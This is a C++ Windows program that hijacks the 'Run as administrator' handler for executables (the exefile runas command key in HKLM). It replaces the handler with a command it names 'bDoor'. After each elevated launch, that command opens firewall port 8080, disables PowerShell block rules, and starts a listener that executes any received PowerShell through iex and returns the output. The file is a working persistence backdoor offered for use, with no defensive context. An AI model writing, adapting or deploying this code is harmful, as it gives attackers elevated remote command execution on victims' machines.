#include <iostream>
#include <Windows.h>
#include <string.h>
using namespace std;

bool CheckTargetRegKey(IN HKEY hive, IN LPCSTR subPath, IN OUT LPCSTR targetSubkey) {

	HKEY key;

	CHAR keyName[128];

	SIZE_T index = 0;

	cout << "[+] Checking if the key " << targetSubkey << " is available..." << endl;
	
	LSTATUS openKStatus = RegOpenKeyExA(hive, subPath, 0, KEY_READ, &key);
	if (openKStatus != ERROR_SUCCESS) {
		cout << "[-] RegOpenKeyA failed with status code " << GetLastError() << endl;
		return FALSE;
	}

	do {
		DWORD size = sizeof(keyName);
		LSTATUS status = RegEnumKeyExA(key, index, keyName, &size, NULL, NULL, NULL, NULL);
		if (status == ERROR_NO_MORE_ITEMS) {
			cout << "[-] " << targetSubkey << " not found." << endl;
			return FALSE;
		}
		else if (status != ERROR_NO_MORE_ITEMS && status != ERROR_SUCCESS) {
			cout << "[-] RegEnumKeyExA failed with status code " << GetLastError() << endl;
			return FALSE;
		}
		cout << "[i] dwIndex: " << index << "   keyName: " << keyName << endl;
		index++;
	} while (strcmp(targetSubkey, keyName) != 0);
	
	cout << "[!] Subkey \"" << targetSubkey << "\" FOUND!" << endl;

	return TRUE;
}

bool modifyTargetSubKey(HKEY hive, LPSTR subPath, size_t subPathSize, LPCSTR targetSubkey, PVOID buffer, LPDWORD bufferSize) {
	strncat_s(subPath, subPathSize, "\\", 2);
	strncat_s(subPath, subPathSize, targetSubkey, strlen(targetSubkey));
	HKEY key;

	DWORD bufferSize1 = *bufferSize;

	cout << "[+] Checking the value inside " << subPath << " before overwriting" << endl;

	LSTATUS status = RegOpenKeyExA(hive, subPath, 0, KEY_READ | KEY_WRITE, &key);
	if (status != ERROR_SUCCESS) {
		cout << "[-] RegOpenKeyA failed with status code " << status << endl;
		cout << "[#] Press any key to exit...";
		getchar();
		return FALSE;
	}

	// Before executing this function, make sure the key has it's data type properly set (dwFlags). RRF_RT_ANY is used to accept any data type.
	LSTATUS status1 = RegGetValueA(hive, subPath, NULL, RRF_RT_ANY, NULL, buffer, bufferSize);
	if (status1 == ERROR_MORE_DATA) {
		cout << "[-] RegOpenKeyA retrieved more data than buffer (0x" << buffer << ") is able to store. Status code " << status1 << endl;
		cout << "[#] Press any key to exit...";
		getchar();
		return FALSE;
	} else if (status1 != ERROR_SUCCESS) {
		cout << "[-] RegOpenKeyA failed with status code " << status1 << endl;
		cout << "[#] Press any key to exit...";
		getchar();
		return FALSE;
	}

	cout << "[i] Key " << subPath << " value:   " << (char*)buffer << endl;
	cout << "[+] Overwriting the value inside " << subPath << endl;

	// Original subkey config -> "%1" %*"
	// Set the value to the command to execute for debug. In this case -> cmd.exe /c \"\"%1\" %* & conhost.exe --headless powershell.exe -NoProfile -Command \"New-NetFirewallRule -DisplayName \\\"TCP 8080 - ALLOW ALL INBOUND\\\" -Direction Inbound -Protocol TCP -LocalPort 8080 -RemoteAddress Any -Action Allow -Profile Any -Enabled True;New-NetFirewallRule -DisplayName \\\"TCP 8080 - ALLOW ALL OUTBOUND\\\" -Direction Outbound -Protocol TCP -LocalPort 8080 -RemoteAddress Any -Action Allow -Profile Any -Enabled True;Get-NetFirewallRule -DisplayName \\\"Windows PowerShell\\\" | Where-Object { $_.Direction -eq \\\"Inbound\\\" -and $_.Action -eq \\\"Block\\\" } | Disable-NetFirewallRule;$l=[Net.Sockets.TcpListener]::new([Net.IPAddress]::Any,8080);$l = [Net.Sockets.TcpListener]::new([Net.IPAddress]::Any, 8080);$l.Start();$c = $l.AcceptTcpClient();$s = $c.GetStream();$b = New-Object byte[] 4096;$y = $s.Read($b, 0, $b.Length);if ($y -gt 0) {$d = [Text.Encoding]::UTF8.GetString($b, 0, $y);$res = [Text.Encoding]::UTF8.GetBytes(\\\"OK!\\\");$s.Write($res, 0, $res.Length);$o=$resultado = (iex $d | Out-String) + \\\"!\\\";$r = [Text.Encoding]::UTF8.GetBytes($o);$s.Write($r, 0, $r.Length);$s.Flush()};$c.Close();$l.Stop()\"\"
	CHAR bDoor[] = "cmd.exe /c \"\"%1\" %* & conhost.exe --headless powershell.exe -NoProfile -Command \"New-NetFirewallRule -DisplayName \\\"TCP 8080 - ALLOW ALL INBOUND\\\" -Direction Inbound -Protocol TCP -LocalPort 8080 -RemoteAddress Any -Action Allow -Profile Any -Enabled True;New-NetFirewallRule -DisplayName \\\"TCP 8080 - ALLOW ALL OUTBOUND\\\" -Direction Outbound -Protocol TCP -LocalPort 8080 -RemoteAddress Any -Action Allow -Profile Any -Enabled True;Get-NetFirewallRule -DisplayName \\\"Windows PowerShell\\\" | Where-Object { $_.Direction -eq \\\"Inbound\\\" -and $_.Action -eq \\\"Block\\\" } | Disable-NetFirewallRule;$l=[Net.Sockets.TcpListener]::new([Net.IPAddress]::Any,8080);$l = [Net.Sockets.TcpListener]::new([Net.IPAddress]::Any, 8080);$l.Start();$c = $l.AcceptTcpClient();$s = $c.GetStream();$b = New-Object byte[] 4096;$y = $s.Read($b, 0, $b.Length);if ($y -gt 0) {$d = [Text.Encoding]::UTF8.GetString($b, 0, $y);$res = [Text.Encoding]::UTF8.GetBytes(\\\"OK!\\\");$s.Write($res, 0, $res.Length);$o=$resultado = (iex $d | Out-String) + \\\"!\\\";$r = [Text.Encoding]::UTF8.GetBytes($o);$s.Write($r, 0, $r.Length);$s.Flush()};$c.Close();$l.Stop()\"\"";
	LSTATUS status2 = RegSetValueExA(key, NULL, 0, REG_SZ, (BYTE*)&bDoor, sizeof(bDoor));
	if (status2 != ERROR_SUCCESS) {
		cout << "[-] RegSetValueExA failed with status code " << GetLastError() << endl;
		cout << "[#] Press any key to exit...";
		getchar();
		return FALSE;
	}

	cout << "[+] Checking the value inside " << subPath << " after overwriting" << endl;

	// Before executing this function, make sure the key has it's data type properly set (dwFlags). RRF_RT_ANY is used to accept any data type.
	LSTATUS status3 = RegGetValueA(hive, subPath, NULL, RRF_RT_ANY, NULL, buffer, &bufferSize1);
	if (status3 == ERROR_MORE_DATA) {
		cout << "[-] RegOpenKeyA retrieved more data than buffer (0x" << buffer << ") is able to store. Status code " << status3 << endl;
		cout << "[#] Press any key to exit...";
		getchar();
		return FALSE;
	}
	else if (status3 != ERROR_SUCCESS) {
		cout << "[-] RegOpenKeyA failed with status code " << status3 << endl;
		cout << "[#] Press any key to exit...";
		getchar();
		return FALSE;
	}

	cout << "[i] Key " << subPath << " value:   " << endl << endl << (char*)buffer << endl << endl;
	cout << "[!] Overwrite successful!" << endl;

	return TRUE;
}

int main() {

	HKEY hive = HKEY_LOCAL_MACHINE;

	CHAR subPath[128] = "SOFTWARE\\Classes\\exefile\\shell\\runas";

	CHAR targetSubkey[] = "command";

	if (!CheckTargetRegKey(hive, subPath, targetSubkey)) {
		cout << "[-] Could not find the target register" << endl;
		return 1;
	};

	CHAR buffer[4096] = {};

	DWORD bufferSize = sizeof(buffer);

	if (!modifyTargetSubKey(hive, subPath, sizeof(subPath), targetSubkey, buffer, &bufferSize)) {
		cout << "[-] Could not modify the target register" << endl;
		return 1;
	}

	cout << "[#] Press any key to exit...";
	getchar();

	return 0;
}
